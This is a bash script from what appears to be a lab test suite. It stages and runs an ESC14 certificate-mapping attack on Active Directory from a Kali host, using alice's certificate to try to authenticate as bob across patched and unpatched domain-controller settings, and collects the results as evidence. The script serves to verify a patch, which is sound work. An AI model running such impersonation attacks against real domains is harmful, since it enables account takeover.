#!/usr/bin/env bash
# Item 30: ESC14 strong mappings with the corrected strings.
#  - 707: SCBE absent and SCBE=2, strong forms plus IssuerSubject in both DN
#    orders.
#  - esc-full (587): IssuerSubject in both DN orders (SCBE is ignored there).
# Uses the persisted alice-mail.pfx (no UPN, SAN email only) so Certipy does not
# refuse the bob authentication on a name check.
set -uo pipefail
BR="${1:-patched-0707}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/30-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
: > "$OUT/run.log"
k() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=20 "$KALI" "export PATH=\$HOME/.local/bin:\$HOME/cep/bin:\$PATH; unset KRB5CCNAME; mkdir -p /tmp/r3/esc14; cd /tmp/r3/esc14; $1" 2>/dev/null; }

k "cp /home/labuser/h19/esc14/alice-mail.pfx /tmp/r3/esc14/alice-mail.pfx 2>/dev/null; ls -l alice-mail.pfx"
# copy the driver
cat "$LAB/w3e/esc14.py" | SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null kali@10.0.1.154 "cat > /tmp/r3/esc14/esc14.py" 2>/dev/null

log "print mode"
k "python3 esc14.py alice-mail.pfx --print > print.txt 2>&1; echo RC=\$? >> print.txt; tail -20 print.txt" | tee -a "$OUT/run.log"

run_forms() {
    local tag="$1"
    log "forms at $tag"
    k "python3 esc14.py alice-mail.pfx issuerserial issuerserial_certutil ski sha1pukey sha1cert issuersubject issuersubject_certutil > forms-$tag.txt 2>&1; echo RC=\$? >> forms-$tag.txt; grep -aE 'form |ldap :|TGT|fail|skip' forms-$tag.txt | tail -30"
}

if [ "$BR" = "patched-0707" ]; then
    for scbe in absent 2; do
        set_dc "$scbe" '' "30-$scbe" | tail -4 | tee -a "$OUT/run.log"
        run_forms "scbe-$scbe" | tee -a "$OUT/run.log"
    done
else
    run_forms "asfound" | tee -a "$OUT/run.log"
fi

mkdir -p "$OUT/kali"
for f in print forms-*; do
    SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null kali@10.0.1.154 "cat /tmp/r3/esc14/$f.txt" 2>/dev/null > "$OUT/kali/$f.txt"
done
{
  echo "item30 ESC14 strong mappings, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  for f in "$OUT"/kali/forms-*.txt; do echo "=== $(basename $f) ==="; grep -aE 'form |ldap :|TGT|fail|skip|RESULT' "$f" 2>/dev/null | tail -30; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM30_DONE"
